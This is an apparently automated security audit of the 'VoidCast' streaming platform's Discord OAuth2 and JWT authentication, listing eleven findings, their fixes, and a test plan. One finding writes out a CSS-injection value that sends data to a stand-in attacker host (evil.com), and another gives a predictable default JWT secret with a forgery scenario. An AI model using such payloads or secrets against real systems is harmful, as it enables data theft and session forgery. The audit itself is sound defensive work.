# VoidCast Phase 5 — Security Audit Report

**Date:** 2026-03-23
**Auditor:** V.I.K.T.O.R (DevSecOps Automated Audit)
**Version:** v0.5-alpha
**Scope:** Discord OAuth2 authentication, JWT implementation, user management, clip system

---

## Table of Contents

1. [Auth Flow Analysis](#auth-flow-analysis)
2. [Threat Model](#threat-model)
3. [Vulnerability Register](#vulnerability-register)
4. [OWASP Top 10 Mapping](#owasp-top-10-mapping)
5. [Secure Configuration Checklist](#secure-configuration-checklist)
6. [Testing Plan](#testing-plan)
7. [DevSecOps Pipeline Recommendations](#devsecops-pipeline-recommendations)

---

## Auth Flow Analysis

### Discord OAuth2 Flow

```
Browser                    VoidCast API                Discord API
   |                           |                           |
   |-- GET /api/auth/discord ->|                           |
   |                           |-- generate state -------->|
   |                           |-- store state (10m TTL) ->|
   |<-- 307 Redirect ---------|                           |
   |-- GET /oauth2/authorize -------------------------------->|
   |<-- User authorizes ---------------------------------------|
   |-- GET /api/auth/callback?code=X&state=Y ->|           |
   |                           |-- validate state          |
   |                           |-- POST /oauth2/token ---->|
   |                           |<-- access_token ----------|
   |                           |-- GET /users/@me -------->|
   |                           |<-- user profile ----------|
   |                           |-- create/update profile   |
   |                           |-- generate JWT (24h)      |
   |<-- 307 /?token=JWT ------|                           |
   |                           |                           |
   |-- WS /ws?token=JWT ----->|                           |
   |                           |-- verify JWT              |
   |                           |-- attach profile to conn  |
   |<== authenticated WS ====>|                           |
```

### JWT Implementation Review

- **Algorithm:** HMAC-SHA256 (custom implementation, no external deps)
- **Header:** `{"alg":"HS256","typ":"JWT"}` (hardcoded)
- **Claims:** `sub` (Discord ID), `username`, `avatar`, `exp` (24h), `iat`
- **Signing:** `hmac.New(sha256.New, []byte(secret))` — correct usage
- **Verification:** Base64URL decode, recompute HMAC, `hmac.Equal` comparison — correct
- **Encoding:** Custom `base64URLEncode`/`base64URLDecode` with proper padding handling

### Token Lifecycle

| Stage | Implementation | Status |
|-------|---------------|--------|
| Creation | `signJWT()` on successful OAuth callback | ✅ |
| Delivery | Redirect URL query param `/?token=jwt` | ❌ CRITICAL |
| Validation | `verifyJWT()` — signature + expiry check | ✅ |
| Expiry | 24 hours from creation | ✅ |
| Revocation | Not implemented | ❌ HIGH |
| Refresh | Not implemented (user must re-auth) | ⚠️ Acceptable for MVP |

---

## Threat Model

### Assets
1. **User Discord tokens** — OAuth2 access tokens (not stored — LOW risk)
2. **JWT signing secret** — compromise = full auth bypass
3. **User profiles** — Discord IDs, usernames, avatars
4. **Admin key** — full platform control
5. **Stream infrastructure** — MediaMTX, recordings

### Threat Actors
1. **Script kiddie** — automated scanning, known exploits
2. **Malicious viewer** — XSS, chat abuse, rate limit abuse
3. **Targeted attacker** — OAuth flow interception, JWT forgery

### Attack Surface

```
                    ┌─────────────────────────┐
                    │     INTERNET            │
                    └──────────┬──────────────┘
                               │
                    ┌──────────▼──────────────┐
                    │   Cloudflare Tunnel      │
                    │   (TLS termination)      │
                    └──────────┬──────────────┘
                               │
            ┌──────────────────┼──────────────────┐
            │                  │                   │
    ┌───────▼───────┐  ┌──────▼──────┐  ┌────────▼────────┐
    │ /api/auth/*   │  │ /ws         │  │ /api/clips/*    │
    │ OAuth flow    │  │ WebSocket   │  │ Clip creation   │
    │ [NO RATE LIM] │  │ [JWT auth]  │  │ [NO RATE LIM]  │
    │ [TOKEN IN URL]│  │ [Rate lim]  │  │                 │
    │ [NO PKCE]     │  │             │  │                 │
    └───────────────┘  └─────────────┘  └─────────────────┘
            │                  │                   │
    ┌───────▼──────────────────▼───────────────────▼──────┐
    │                   Go Backend                         │
    │  [In-memory users] [Weak JWT secret fallback]       │
    │  [No token revocation] [ChatColor not validated]    │
    └─────────────────────────────────────────────────────┘
```

---

## Vulnerability Register

### VCAST-AUTH-001 — JWT Token in URL (CRITICAL)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-001 |
| **Severity** | 🔴 CRITICAL |
| **CWE** | CWE-598 (Use of GET Request Method With Sensitive Query Strings) |
| **Description** | `handleAuthCallback` redirects to `/?token=<JWT>`. The JWT is exposed in the browser URL bar, browser history, server access logs, and any `Referer` header sent to external resources (images, scripts, analytics). |
| **Attack Scenario** | 1. User authenticates via Discord OAuth. 2. JWT appears in URL: `https://live.voidsecurity.tech/?token=eyJ...`. 3. User clicks external link or browser history is accessed. 4. Attacker obtains JWT from Referer header, shared screenshot, shoulder surfing, or log files. 5. Attacker impersonates user for up to 24 hours. |
| **Remediation** | Replace URL redirect with short-lived auth code exchange pattern: (1) Generate random 32-byte hex auth code with 30s TTL. (2) Redirect to `/?auth_code=<code>`. (3) Frontend calls `POST /api/auth/exchange` with auth code. (4) Server returns JWT in response body. Auth code is single-use, short-lived, and not a credential. |
| **Status** | ✅ FIXED |

### VCAST-AUTH-002 — No PKCE (HIGH)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-002 |
| **Severity** | 🟠 HIGH |
| **CWE** | CWE-345 (Insufficient Verification of Data Authenticity) |
| **Description** | OAuth2 authorization code flow does not implement PKCE (Proof Key for Code Exchange, RFC 7636). Public clients (browser SPAs) are vulnerable to authorization code interception attacks. |
| **Attack Scenario** | 1. Attacker on same network intercepts the authorization code from the callback URL. 2. Attacker exchanges the code before the legitimate client. 3. Attacker obtains access token and creates a session as the victim. |
| **Remediation** | Implement S256 PKCE: (1) Generate random `code_verifier` (32 bytes). (2) Compute `code_challenge = BASE64URL(SHA256(code_verifier))`. (3) Send `code_challenge` + `code_challenge_method=S256` in authorize request. (4) Send `code_verifier` in token exchange. Store verifier server-side with the state. |
| **Status** | ✅ FIXED |

### VCAST-AUTH-003 — Weak JWT Secret Fallback (HIGH)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-003 |
| **Severity** | 🟠 HIGH |
| **CWE** | CWE-1188 (Insecure Default Initialization of Resource) |
| **Description** | `JWT_SECRET` defaults to `adminKey + "_jwt_void"`. If `ADMIN_KEY` is not set, it defaults to `"voidcast-admin"`, making the JWT secret `"voidcast-admin_jwt_void"` — fully predictable. An attacker can forge arbitrary JWTs. |
| **Attack Scenario** | 1. Attacker guesses default JWT secret. 2. Attacker crafts JWT with arbitrary `sub` (Discord ID). 3. Attacker connects to WebSocket with forged JWT. 4. Attacker impersonates any user, including admins. |
| **Remediation** | On startup, require `JWT_SECRET` env var with minimum 32 characters. Log FATAL and `os.Exit(1)` if not set. Allow bypass only when `DEV_MODE=true` is set (with a warning log). |
| **Status** | ✅ FIXED |

### VCAST-AUTH-004 — No Token Revocation (HIGH)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-004 |
| **Severity** | 🟠 HIGH |
| **CWE** | CWE-613 (Insufficient Session Expiration) |
| **Description** | No mechanism to invalidate JWTs before their 24-hour expiry. Compromised tokens remain valid. No logout endpoint exists. |
| **Attack Scenario** | 1. User's JWT is stolen (via VCAST-AUTH-001 or other means). 2. User has no way to invalidate the token. 3. Attacker has 24-hour window to impersonate the user. |
| **Remediation** | (1) Add `jti` (JWT ID) claim — random unique identifier per token. (2) Maintain server-side revoked token set with TTL cleanup. (3) Add `POST /api/auth/logout` that adds the token's `jti` to the revocation set. (4) Check revocation set in `verifyJWT`. |
| **Status** | ✅ FIXED |

### VCAST-AUTH-005 — In-Memory User Storage (MEDIUM)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-005 |
| **Severity** | 🟡 MEDIUM |
| **CWE** | CWE-402 (Transmission of Private Resources into a New Sphere) |
| **Description** | All user profiles are stored in a Go map. Container restart loses all user data — profiles, badges, message counts, admin flags. |
| **Attack Scenario** | Not a direct attack vector, but operational risk. Admin badges and permissions lost on restart. Users must re-authenticate. |
| **Remediation** | Add file-based JSON persistence at `/data/users.json`. Load on startup, debounced save on changes, flush on graceful shutdown. Path is Docker volume mountable. |
| **Status** | ✅ FIXED |

### VCAST-AUTH-006 — No Rate Limiting on Auth Endpoints (MEDIUM)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-006 |
| **Severity** | 🟡 MEDIUM |
| **CWE** | CWE-770 (Allocation of Resources Without Limits) |
| **Description** | `/api/auth/discord` and `/api/auth/callback` have no rate limiting. Attacker can generate unlimited OAuth states, exhausting memory, or abuse the callback endpoint. |
| **Attack Scenario** | 1. Attacker sends thousands of requests to `/api/auth/discord`. 2. Each request creates a state entry in memory. 3. Memory exhaustion or OAuth state map grows unbounded before 10-min cleanup. |
| **Remediation** | Add per-IP rate limiter: 5 requests per minute for auth endpoints. Return 429 Too Many Requests when exceeded. |
| **Status** | ✅ FIXED |

### VCAST-AUTH-007 — ChatColor Not Validated (MEDIUM)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-007 |
| **Severity** | 🟡 MEDIUM |
| **CWE** | CWE-79 (Cross-site Scripting) |
| **Description** | Admin badge endpoint (`/api/admin/badge`) accepts arbitrary `chatColor` string without validation. If frontend renders this in a `style` attribute, CSS injection is possible. |
| **Attack Scenario** | 1. Admin (or attacker with admin key) sets `chatColor` to `#fff;background:url(https://evil.com/steal?)`. 2. Frontend renders `style="color: #fff;background:url(https://evil.com/steal?)"`. 3. CSS-based data exfiltration or UI manipulation. |
| **Remediation** | Validate hex color format: `^#[0-9a-fA-F]{6}$`. Reject any value that doesn't match. |
| **Status** | ✅ FIXED |

### VCAST-AUTH-008 — Clip Creation No Rate Limit (MEDIUM)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-008 |
| **Severity** | 🟡 MEDIUM |
| **CWE** | CWE-770 (Allocation of Resources Without Limits) |
| **Description** | `/api/clips/create` has no rate limiting. Attacker can spam clip creation, flooding the clip list and broadcast channel. |
| **Attack Scenario** | 1. Attacker sends rapid POST requests to `/api/clips/create`. 2. Clip list fills to maxClips (100) with spam. 3. Each clip triggers a broadcast alert to all connected users. |
| **Remediation** | Add per-IP rate limiter: 1 clip per 10 seconds (0.1 req/s, burst 1). |
| **Status** | ✅ FIXED |

### VCAST-AUTH-009 — Discord Access Token Not Stored (LOW)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-009 |
| **Severity** | 🟢 LOW |
| **CWE** | N/A |
| **Description** | Discord access token is used once to fetch user info, then discarded. Cannot revoke Discord authorization programmatically if needed. |
| **Attack Scenario** | If a user account is compromised, VoidCast cannot revoke the Discord authorization. User must manually deauthorize via Discord settings. |
| **Remediation** | Acceptable for MVP. For future: store encrypted access/refresh tokens, add Discord token revocation on user ban. |
| **Status** | ⚠️ OPEN (Accepted Risk) |

### VCAST-AUTH-010 — OAuth State In-Memory (LOW)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-010 |
| **Severity** | 🟢 LOW |
| **CWE** | CWE-613 (Insufficient Session Expiration) |
| **Description** | OAuth states are stored in-memory. Container restart during an active OAuth flow will cause the callback to fail with "invalid state". |
| **Attack Scenario** | Not an attack vector. Operational edge case — user gets an auth error if server restarts mid-flow. 10-minute TTL limits the window. |
| **Remediation** | Acceptable for MVP. Short TTL and single-server deployment mitigate. User can simply retry. |
| **Status** | ⚠️ OPEN (Accepted Risk) |

### VCAST-AUTH-011 — hmac.Equal on Base64 Strings (INFO)

| Field | Value |
|-------|-------|
| **ID** | VCAST-AUTH-011 |
| **Severity** | ℹ️ INFO |
| **CWE** | CWE-208 (Observable Timing Discrepancy) |
| **Description** | `verifyJWT` compares base64-encoded signatures via `hmac.Equal([]byte(parts[2]), []byte(expectedSig))`. While `hmac.Equal` IS constant-time, comparing raw bytes before encoding would be more canonical and avoid any theoretical timing leak from base64 string length differences. |
| **Attack Scenario** | No practical attack. `hmac.Equal` provides constant-time comparison regardless of encoding. Base64URL output of SHA256 HMAC is always the same length. |
| **Remediation** | Optional: compare raw `mac.Sum(nil)` bytes against decoded `parts[2]` bytes. Low priority. |
| **Status** | ⚠️ OPEN (Informational) |

---

## OWASP Top 10 Mapping

| OWASP 2021 | VoidCast Findings |
|------------|-------------------|
| **A01 Broken Access Control** | VCAST-AUTH-001 (token in URL), VCAST-AUTH-004 (no revocation) |
| **A02 Cryptographic Failures** | VCAST-AUTH-003 (weak JWT secret fallback) |
| **A03 Injection** | VCAST-AUTH-007 (CSS injection via chatColor) |
| **A04 Insecure Design** | VCAST-AUTH-002 (no PKCE), VCAST-AUTH-005 (in-memory storage) |
| **A05 Security Misconfiguration** | VCAST-AUTH-003 (default secret) |
| **A07 Identification & Auth Failures** | VCAST-AUTH-001, VCAST-AUTH-002, VCAST-AUTH-004 |
| **A08 Software & Data Integrity** | VCAST-AUTH-002 (authorization code interception) |

---

## Secure Configuration Checklist

### Required Environment Variables
- [ ] `JWT_SECRET` — minimum 32 characters, cryptographically random
- [ ] `ADMIN_KEY` — strong, unique, not default
- [ ] `DISCORD_CLIENT_ID` — valid Discord application
- [ ] `DISCORD_CLIENT_SECRET` — kept secret, never committed
- [ ] `DISCORD_REDIRECT_URI` — HTTPS only, matches Discord app config

### TLS & Network
- [ ] Cloudflare Tunnel active (no exposed ports)
- [ ] All Docker ports bound to `127.0.0.1`
- [ ] `Referrer-Policy: no-referrer` header set in nginx
- [ ] HSTS enabled via Cloudflare

### Secrets Management
- [ ] `.env` file excluded from git (`.gitignore`)
- [ ] No secrets in Docker image layers
- [ ] JWT secret rotated periodically (manual process for MVP)

### Container Security
- [ ] Non-root user in Dockerfile
- [ ] Read-only filesystem where possible
- [ ] Resource limits (memory, CPU) in docker-compose
- [ ] `/data` volume mounted for user persistence

---

## Testing Plan

### Manual Tests

| Test | Steps | Expected |
|------|-------|----------|
| Auth code exchange | 1. Login via Discord. 2. Check redirect URL. 3. Verify no JWT in URL. | URL contains `auth_code` only, not JWT |
| Auth code single-use | 1. Get auth code. 2. Exchange once. 3. Try again. | Second exchange returns 400 |
| Auth code TTL | 1. Get auth code. 2. Wait 31 seconds. 3. Try exchange. | Returns 400 (expired) |
| JWT secret validation | 1. Unset JWT_SECRET. 2. Start server. | Server exits with FATAL log |
| DEV_MODE bypass | 1. Set DEV_MODE=true, unset JWT_SECRET. 2. Start server. | Server starts with WARNING |
| Token revocation | 1. Login. 2. Call `/api/auth/logout`. 3. Use old token. | Old token returns 401 |
| Auth rate limit | 1. Send 6 requests to `/api/auth/discord` in 1 minute. | 6th request returns 429 |
| ChatColor validation | 1. Set chatColor to `red`. | Returns 400 |
| ChatColor valid | 1. Set chatColor to `#ff0000`. | Returns 200 |
| Clip rate limit | 1. Create 2 clips within 10 seconds. | 2nd returns 429 |
| User persistence | 1. Login. 2. Restart container. 3. Check `/api/auth/me`. | Profile persists |
| PKCE flow | 1. Initiate OAuth. 2. Check Discord authorize URL has `code_challenge`. | Challenge param present |

### Automated Tests (Go)

```go
// TestAuthCodeExchange — verify single-use, TTL, and JWT delivery
// TestJWTRevocation — verify logout invalidates token
// TestChatColorValidation — valid and invalid hex colors
// TestRateLimiter — burst and sustained rate limits
// TestUserPersistence — save/load/flush cycle
// TestPKCE — verifier/challenge generation and validation
```

---

## DevSecOps Pipeline Recommendations

### Static Analysis (SAST)
- **gosec** — Go security checker (`gosec ./...`)
- **semgrep** — custom rules for JWT handling patterns
- **staticcheck** — Go linter with security rules

### Dependency Scanning
- **govulncheck** — Go vulnerability database scanner
- **Snyk / Dependabot** — automated CVE monitoring for `go.sum`

### Container Scanning
- **Trivy** — scan Docker images for OS/package vulns
- **Docker Scout** — built-in Docker vulnerability scanning
- **Grype** — SBOM-based container scanner

### Runtime
- **Rate limit monitoring** — alert on sustained 429 responses
- **JWT error monitoring** — alert on signature validation failures (potential forgery attempts)
- **Audit log** — log all auth events (login, logout, revocation)

### CI/CD Integration
```yaml
# Example GitHub Actions step
- name: Security Scan
  run: |
    go install golang.org/x/vuln/cmd/govulncheck@latest
    govulncheck ./...
    docker run --rm -v $(pwd):/app securego/gosec /app/...
    docker run --rm -v /var/run/docker.sock:/var/run/docker.sock aquasec/trivy image voidcast-api:latest
```

---

## Summary

| Severity | Total | Fixed | Open |
|----------|-------|-------|------|
| CRITICAL | 1 | 1 | 0 |
| HIGH | 3 | 3 | 0 |
| MEDIUM | 4 | 4 | 0 |
| LOW | 2 | 0 | 2 (accepted) |
| INFO | 1 | 0 | 1 (informational) |
| **Total** | **11** | **8** | **3** |

All CRITICAL, HIGH, and MEDIUM vulnerabilities have been remediated in the Phase 5 security hardening pass.
